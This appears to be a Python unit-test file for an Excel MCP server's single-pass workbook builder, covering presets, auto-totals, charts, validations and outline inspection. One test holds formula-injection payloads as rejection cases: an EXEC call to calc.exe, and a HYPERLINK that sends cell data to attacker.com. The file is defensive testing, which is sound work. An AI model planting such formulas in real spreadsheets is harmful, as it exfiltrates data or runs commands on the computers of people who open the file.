"""Tests for single-pass batch workbook building, presets, and outline inspection."""

from __future__ import annotations

import os
import tempfile
from typing import Any, cast
import unittest
from unittest.mock import patch
import zipfile

import openpyxl
from openpyxl.xml.functions import fromstring as xml_fromstring

from excel_mcp.core.builder import SheetSpec, build_single_pass_workbook
from excel_mcp.core.calculations import FormulaSecurityError
from excel_mcp.core.data import batch_write_matrix
from excel_mcp.core.presets import PRESETS, auto_fit_column_widths, get_preset
from excel_mcp.core.search import inspect_workbook_outline
from excel_mcp.exceptions.exception_core import SheetNotFoundError, ValidationError
from excel_mcp.tools.batch_tools import (
    build_workbook,
)


class TestBatchTools(unittest.TestCase):
    """Test suite for batch builder, presets, and lightweight outline inspection."""

    def setUp(self) -> None:
        self.temp_dir = tempfile.TemporaryDirectory()
        self._env_patch = patch.dict(os.environ, {"EXCEL_MCP_DIRS": self.temp_dir.name})
        self._env_patch.start()

    def tearDown(self) -> None:
        self._env_patch.stop()
        self.temp_dir.cleanup()

    def test_presets_exist(self) -> None:
        """Verify all standard presets exist with required styling attributes."""
        for name in ["corporate", "financial", "modern", "compact"]:
            self.assertIn(name, PRESETS)
            preset = get_preset(name)
            self.assertIn("font_name", preset)
            self.assertIn("header_fill", preset)
            self.assertIn("header_font_color", preset)
            self.assertIn("zebra_fill", preset)
            self.assertIn("currency_format", preset)

    def test_build_single_pass_workbook(self) -> None:
        """Verify single-pass workbook creation with headers, data, zebra styles, and totals."""
        wb_path = os.path.join(self.temp_dir.name, "test_report.xlsx")
        sheets = [
            {
                "name": "Revenue",
                "title": "ANNUAL REVENUE 2026",
                "headers": ["Quarter", "Target", "Actual"],
                "rows": [
                    ["Q1", 100000, 115000],
                    ["Q2", 120000, 128000],
                    ["Q3", 130000, 135000],
                ],
                "currency_columns": [1, 2],
                "auto_totals": [1, 2],
            },
            {
                "name": "Headcount",
                "headers": ["Department", "Employees"],
                "rows": [
                    ["Engineering", 45],
                    ["Sales", 30],
                    ["Marketing", 15],
                ],
                "auto_totals": [1],
            },
        ]

        result = build_single_pass_workbook(
            filename=wb_path,
            sheets=sheets,
            preset="financial",
            auto_fit=True,
        )

        self.assertEqual(result.total_rows_inserted, 6)
        self.assertEqual(len(result.sheets_created), 2)
        self.assertTrue(os.path.exists(wb_path))

        # Inspect generated workbook with openpyxl
        wb = openpyxl.load_workbook(wb_path)
        self.assertIn("Revenue", wb.sheetnames)
        self.assertIn("Headcount", wb.sheetnames)

        rev_ws = wb["Revenue"]
        # Title banner check
        self.assertEqual(rev_ws.cell(row=1, column=1).value, "ANNUAL REVENUE 2026")
        # Check auto totals formula
        # Row 1 is banner, Row 2 is blank, Row 3 is headers, Rows 4,5,6 are data, Row 7 is Total
        total_cell = rev_ws.cell(row=7, column=2)
        self.assertTrue(str(total_cell.value).startswith("=SUM(B4:B6)"))

    def test_inspect_workbook_outline(self) -> None:
        """Verify lightweight outline inspection without loading entire cell matrices."""
        wb_path = os.path.join(self.temp_dir.name, "outline_test.xlsx")
        sheets = [
            {
                "name": "DataSheet",
                "headers": ["ID", "Name", "Score"],
                "rows": [
                    [1, "Alice", 95],
                    [2, "Bob", 88],
                ],
            }
        ]
        build_single_pass_workbook(filename=wb_path, sheets=sheets, preset="modern")

        outline = inspect_workbook_outline(wb_path)
        self.assertEqual(outline.sheet_count, 1)
        self.assertEqual(outline.sheets[0].name, "DataSheet")
        self.assertIn("ID", outline.sheets[0].headers)
        self.assertIn("Score", outline.sheets[0].headers)

    def test_batch_write_matrix(self) -> None:
        """Verify atomic 2D matrix writing."""
        wb_path = os.path.join(self.temp_dir.name, "batch_test.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "Grid", "headers": ["A", "B", "C"], "rows": [[1, 2, 3]]}],
        )

        write_res = batch_write_matrix(
            filename=wb_path,
            sheet_name="Grid",
            start_cell="B5",
            data_matrix=[
                ["Data 1", 100],
                ["Data 2", 200],
            ],
        )

        self.assertEqual(write_res.rows_affected, 2)
        self.assertEqual(write_res.columns_affected, 2)
        self.assertEqual(write_res.cells_updated, 4)

        wb = openpyxl.load_workbook(wb_path)
        ws = wb["Grid"]
        self.assertEqual(ws["B5"].value, "Data 1")
        self.assertEqual(ws["C5"].value, 100)
        self.assertEqual(ws["B6"].value, "Data 2")
        self.assertEqual(ws["C6"].value, 200)

    def test_batch_write_invalid_sheet_name_raises(self) -> None:
        """Verify batch_write_matrix raises SheetNotFoundError if sheet does not exist."""
        wb_path = os.path.join(self.temp_dir.name, "missing_sheet.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "ValidSheet", "rows": [[1]]}],
        )
        with self.assertRaises(SheetNotFoundError):
            batch_write_matrix(
                filename=wb_path,
                sheet_name="NonExistentSheet",
                start_cell="A1",
                data_matrix=[[10]],
            )

    def test_formula_injection_prevention(self) -> None:
        """Verify dangerous formula patterns are rejected in batch matrix and build."""
        wb_path = os.path.join(self.temp_dir.name, "formula_sec.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[{"name": "SecSheet", "rows": [[1]]}],
        )

        # 1. Reject dangerous functions in batch_write_matrix
        with self.assertRaises(FormulaSecurityError):
            batch_write_matrix(
                filename=wb_path,
                sheet_name="SecSheet",
                start_cell="A1",
                data_matrix=[['=EXEC("calc.exe")']],
            )

        # 2. Reject injection patterns in build_single_pass_workbook
        with self.assertRaises(FormulaSecurityError):
            build_single_pass_workbook(
                filename=os.path.join(self.temp_dir.name, "bad_build.xlsx"),
                sheets=[
                    {
                        "name": "Exploit",
                        "rows": [['=HYPERLINK("http://attacker.com?data=" & A1)']],
                    }
                ],
            )

    def test_outline_header_detection_with_title_banner(self) -> None:
        """Verify outline inspection detects headers on row 3 when row 1 is a title banner."""
        wb_path = os.path.join(self.temp_dir.name, "banner_outline.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {
                    "name": "Report",
                    "title": "EXECUTIVE SUMMARY",
                    "headers": ["Department", "Budget", "Actual"],
                    "rows": [["IT", 50000, 48000]],
                }
            ],
        )

        outline = inspect_workbook_outline(wb_path)
        sheet = outline.sheets[0]
        self.assertEqual(sheet.header_row, 3)
        self.assertEqual(sheet.headers, ["Department", "Budget", "Actual"])

    def test_chart_failure_does_not_corrupt_sheet_cells(self) -> None:
        """Verify chart rendering exceptions produce warnings without polluting sheet cells."""
        wb_path = os.path.join(self.temp_dir.name, "chart_warn.xlsx")
        build_single_pass_workbook(
            filename=wb_path,
            sheets=[
                {
                    "name": "ChartSheet",
                    "headers": ["A", "B"],
                    "rows": [[1, 2]],
                    "chart": {
                        "type": "bar",
                        "data_column": 999,
                    },  # out of bounds column
                }
            ],
        )
        self.assertTrue(os.path.exists(wb_path))
        wb = openpyxl.load_workbook(wb_path)
        ws = wb["ChartSheet"]
        for row in ws.iter_rows(values_only=True):
            for cell_val in row:
                if cell_val is not None:
                    self.assertNotIn("Chart generation error", str(cell_val))
        wb.close()

    def test_tool_wrapper_security(self) -> None:
        """Verify MCP batch tool security rejects forbidden paths."""
        res = build_workbook(
            filename="/etc/forbidden_excel.xlsx",
            sheets=[{"name": "S", "rows": [[1]]}],
        )
        self.assertEqual(res["status"], "error")
        self.assertIn("Access denied", res["message"])
        self.assertEqual(res["error_type"], "PermissionError")

    def test_build_workbook_uniform_font_override_and_navigation(self) -> None:
        """Verify uniform font overrides, <=12pt banners, and freeze/filter settings."""
        target = os.path.join(self.temp_dir.name, "uniform_arial.xlsx")
        res = build_workbook(
            filename=target,
            preset="corporate",
            font_name="Arial",
            font_size=11,
            sheets=[
                {
                    "name": "Ledger",
                    "title": "MONTHLY LEDGER",
                    "headers": ["Item", "Amount"],
                    "rows": [["Hosting", 120.0], ["Domain", 20.0]],
                    "auto_totals": [1],
                    "freeze_panes": "A4",
                    "auto_filter": True,
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        wb = openpyxl.load_workbook(target)
        ws = wb["Ledger"]
        self.assertEqual(ws["A1"].font.name, "Arial")
        self.assertLessEqual(ws["A1"].font.size, 12)
        self.assertEqual(ws["A3"].font.name, "Arial")
        self.assertEqual(ws["A3"].font.size, 11)
        self.assertEqual(ws["A4"].font.name, "Arial")
        self.assertEqual(ws["A4"].font.size, 11)
        self.assertEqual(ws["B6"].font.name, "Arial")
        self.assertEqual(ws["B6"].font.size, 11)
        self.assertEqual(ws.freeze_panes, "A4")
        self.assertEqual(ws.auto_filter.ref, "A3:B5")
        wb.close()

    def test_build_workbook_dynamic_totals_validations_and_multi_charts(self) -> None:
        """Verify per-column auto_totals aggregations, inline data_validations, and charts list."""
        target = os.path.join(self.temp_dir.name, "dynamic_report.xlsx")
        res = build_workbook(
            filename=target,
            sheets=[
                {
                    "name": "KPI",
                    "headers": ["Status", "Revenue", "Margin", "Items", "Sub"],
                    "rows": [
                        ["Open", 1000.0, 0.25, 2, 500.0],
                        ["Closed", 2000.0, 0.35, 4, 700.0],
                    ],
                    "auto_totals": {
                        "Revenue": "SUM",
                        "Margin": "AVERAGE",
                        "Items": "MAX",
                        "Sub": "SUBTOTAL",
                    },
                    "data_validations": [
                        {
                            "range": "A2:A3",
                            "type": "list",
                            "formula1": '"Open,Closed"',
                        }
                    ],
                    "charts": [
                        {
                            "type": "bar",
                            "title": "Revenue",
                            "data_column": 2,
                            "label_column": 1,
                        },
                        {
                            "type": "line",
                            "title": "Margin",
                            "data_column": 3,
                            "label_column": 1,
                            "position": "G2",
                        },
                    ],
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        self.assertEqual(res["data"]["charts_created"], 2)

        wb = openpyxl.load_workbook(target)
        ws = wb["KPI"]
        self.assertEqual(ws["B4"].value, "=SUM(B2:B3)")
        self.assertEqual(ws["C4"].value, "=AVERAGE(C2:C3)")
        self.assertEqual(ws["D4"].value, "=MAX(D2:D3)")
        self.assertEqual(ws["E4"].value, "=SUBTOTAL(9,E2:E3)")
        self.assertEqual(len(ws.data_validations.dataValidation), 1)
        self.assertEqual(
            ws.data_validations.dataValidation[0].formula1, '"Open,Closed"'
        )
        self.assertEqual(len(ws._charts), 2)
        wb.close()

    def test_build_workbook_zero_validation_json_totals_and_failed_chart_count(
        self,
    ) -> None:
        """Verify formula1=0 validation, stringified JSON auto_totals keys, and chart count."""
        target = os.path.join(self.temp_dir.name, "edge_cases.xlsx")
        res = build_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Edges",
                    "headers": ["Item", "Qty", "Price"],
                    "rows": [["Pen", 0, 2.5], ["Book", 5, 10.0]],
                    "auto_totals": {"1": "SUM", "Price": "AVERAGE"},
                    "data_validations": [
                        {
                            "range": "B2:B3",
                            "validation_type": "whole",
                            "operator": "greaterThanOrEqual",
                            "formula1": 0,
                        }
                    ],
                    "charts": {
                        "type": "bar",
                        "title": "Bad",
                        "data_column": 999,
                    },
                }
            ],
        )
        self.assertEqual(res["status"], "success")
        self.assertEqual(res["data"]["charts_created"], 0)
        self.assertTrue(res["data"]["warnings"])

        wb = openpyxl.load_workbook(target)
        ws = wb["Edges"]
        self.assertEqual(ws["B4"].value, "=SUM(B2:B3)")
        self.assertEqual(ws["C4"].value, "=AVERAGE(C2:C3)")
        self.assertEqual(len(ws.data_validations.dataValidation), 1)
        self.assertEqual(ws.data_validations.dataValidation[0].formula1, "0")
        wb.close()

    def test_build_workbook_validates_sheet_specs_and_names(self) -> None:
        """Verify SheetSpec validation, sheet name rules, and duplicate sheet rejection."""
        with self.assertRaises(Exception):
            SheetSpec.model_validate({"name": "Bad", "rows": "not-a-list"})

        target = os.path.join(self.temp_dir.name, "invalid_spec.xlsx")
        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=cast(Any, [{"name": "Bad", "rows": "not-a-list"}]),
            )

        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=[{"name": "Invalid/Name", "rows": [[1]]}],
            )

        with self.assertRaises(ValidationError):
            build_single_pass_workbook(
                filename=target,
                sheets=[
                    {"name": "Summary", "rows": [[1]]},
                    {"name": "summary", "rows": [[2]]},
                ],
            )

    def test_auto_totals_true_skips_text_and_bool_columns(self) -> None:
        """Verify auto_totals=True only sums numeric, currency, or explicitly numeric columns."""
        target = os.path.join(self.temp_dir.name, "auto_totals_numeric_only.xlsx")
        build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Mixed",
                    "headers": [
                        "Item",
                        "Status",
                        "Active",
                        "Qty",
                        "Amount",
                        "EmptyCurr",
                        "EmptyNum",
                    ],
                    "rows": [
                        ["Alpha", "Open", True, 10, 25.5, None, None],
                        ["Beta", "Closed", False, 20, 30.0, None, None],
                    ],
                    "currency_columns": ["EmptyCurr"],
                    "numeric_columns": ["EmptyNum"],
                    "auto_totals": True,
                }
            ],
        )

        wb = openpyxl.load_workbook(target)
        ws = wb["Mixed"]
        self.assertEqual(ws["A4"].value, "Total")
        self.assertIsNone(ws["B4"].value)
        self.assertIsNone(ws["C4"].value)
        self.assertEqual(ws["D4"].value, "=SUM(D2:D3)")
        self.assertEqual(ws["E4"].value, "=SUM(E2:E3)")
        self.assertEqual(ws["F4"].value, "=SUM(F2:F3)")
        self.assertEqual(ws["G4"].value, "=SUM(G2:G3)")
        self.assertEqual(ws["B4"].number_format, "General")
        self.assertEqual(ws["C4"].number_format, "General")
        self.assertEqual(ws["F4"].number_format, "$#,##0.00")
        self.assertEqual(ws["G4"].number_format, "#,##0.00")
        wb.close()

    def test_auto_fit_ignores_merged_title_banner_but_keeps_vertical_merge(
        self,
    ) -> None:
        """Verify wide merged title banners do not stretch Column A, while vertical merges still count."""
        target = os.path.join(self.temp_dir.name, "wide_banner.xlsx")
        build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Banner",
                    "title": (
                        "EXECUTIVE ANNUAL CONSOLIDATED FINANCIAL PERFORMANCE "
                        "DASHBOARD REPORT 2026"
                    ),
                    "headers": ["ID", "Category", "Value"],
                    "rows": [
                        ["A1", "Ops", 100],
                        ["A2", "Sales", 200],
                    ],
                }
            ],
            auto_fit=True,
        )

        wb = openpyxl.load_workbook(target)
        ws = wb["Banner"]
        self.assertEqual(ws.column_dimensions["A"].width, 12)
        wb.close()

        vertical_wb = openpyxl.Workbook()
        vertical_ws = vertical_wb.active
        assert vertical_ws is not None
        vertical_ws["A1"] = "Cat"
        vertical_ws["B1"] = "Val"
        vertical_ws.merge_cells("A2:A4")
        vertical_ws["A2"] = "Vertical Merged Category"
        vertical_ws["B2"] = 10
        auto_fit_column_widths(vertical_ws)
        self.assertEqual(
            vertical_ws.column_dimensions["A"].width,
            len("Vertical Merged Category") + 4,
        )
        vertical_wb.close()
    def test_builder_cartesian_and_scatter_charts_emit_valid_ooxml(self) -> None:
        """Verify builder bar, line, area, and scatter charts emit valid OOXML axes and scatter settings."""
        chart_ns = {"c": "http://schemas.openxmlformats.org/drawingml/2006/chart"}

        for ctype in ("bar", "line", "area", "scatter"):
            target = os.path.join(self.temp_dir.name, f"builder_{ctype}.xlsx")
            result = build_single_pass_workbook(
                filename=target,
                sheets=[
                    {
                        "name": "Metrics",
                        "headers": ["X", "Value"],
                        "rows": [[1, 10], [2, 20], [3, 15]],
                        "chart": {
                            "type": ctype,
                            "title": f"{ctype.title()} Chart",
                            "data_column": 2,
                            "label_column": 1,
                        },
                    }
                ],
            )
            self.assertEqual(result.charts_created, 1)
            self.assertEqual(result.warnings, [])

            with zipfile.ZipFile(target) as zf:
                root = xml_fromstring(zf.read("xl/charts/chart1.xml"))

            plot_area = root.find(".//c:plotArea", chart_ns)
            self.assertIsNotNone(plot_area)
            assert plot_area is not None

            axes = [
                child
                for child in plot_area
                if child.tag.endswith(("catAx", "valAx", "dateAx", "serAx"))
            ]
            self.assertEqual(len(axes), 2)
            ax_positions = []
            for axis in axes:
                ax_pos = axis.find("./c:axPos", chart_ns)
                delete_el = axis.find("./c:delete", chart_ns)
                tick_lbl = axis.find("./c:tickLblPos", chart_ns)
                self.assertIsNotNone(ax_pos)
                self.assertIsNotNone(delete_el)
                self.assertIsNotNone(tick_lbl)
                assert ax_pos is not None
                assert delete_el is not None
                assert tick_lbl is not None
                self.assertEqual(delete_el.attrib.get("val"), "0")
                self.assertEqual(tick_lbl.attrib.get("val"), "nextTo")
                ax_positions.append(ax_pos.attrib.get("val"))
            self.assertEqual(ax_positions, ["b", "l"])

            if ctype == "scatter":
                scatter_style = root.find(".//c:scatterChart/c:scatterStyle", chart_ns)
                self.assertIsNotNone(scatter_style)
                assert scatter_style is not None
                self.assertEqual(scatter_style.attrib.get("val"), "marker")

                ser = root.find(".//c:scatterChart/c:ser", chart_ns)
                self.assertIsNotNone(ser)
                assert ser is not None
                tx_formula = ser.find("./c:tx/c:strRef/c:f", chart_ns)
                self.assertIsNotNone(tx_formula)
                assert tx_formula is not None
                self.assertTrue(str(tx_formula.text).endswith("B1"))
                marker_symbol = ser.find("./c:marker/c:symbol", chart_ns)
                self.assertIsNotNone(marker_symbol)
                assert marker_symbol is not None
                self.assertNotIn(marker_symbol.attrib.get("val"), (None, "", "none"))

    def test_builder_pie_chart_empty_title_and_style_id(self) -> None:
        """Verify builder pie chart skips Cartesian axes, omits empty titles, and applies style_id."""
        chart_ns = {"c": "http://schemas.openxmlformats.org/drawingml/2006/chart"}
        target = os.path.join(self.temp_dir.name, "builder_pie.xlsx")
        result = build_single_pass_workbook(
            filename=target,
            sheets=[
                {
                    "name": "Share",
                    "headers": ["Segment", "Amount"],
                    "rows": [["A", 40], ["B", 60]],
                    "chart": {
                        "type": "pie",
                        "title": "",
                        "style_id": 15,
                        "data_column": 2,
                        "label_column": 1,
                    },
                }
            ],
        )
        self.assertEqual(result.charts_created, 1)

        with zipfile.ZipFile(target) as zf:
            root = xml_fromstring(zf.read("xl/charts/chart1.xml"))
        style_el = root.find("./c:style", chart_ns)
        self.assertIsNotNone(style_el)
        assert style_el is not None
        self.assertEqual(style_el.attrib.get("val"), "15")
        self.assertIsNotNone(root.find(".//c:pieChart", chart_ns))
        self.assertEqual(root.findall(".//c:axPos", chart_ns), [])
        self.assertEqual(root.findall(".//c:title", chart_ns), [])


if __name__ == "__main__":
    unittest.main()
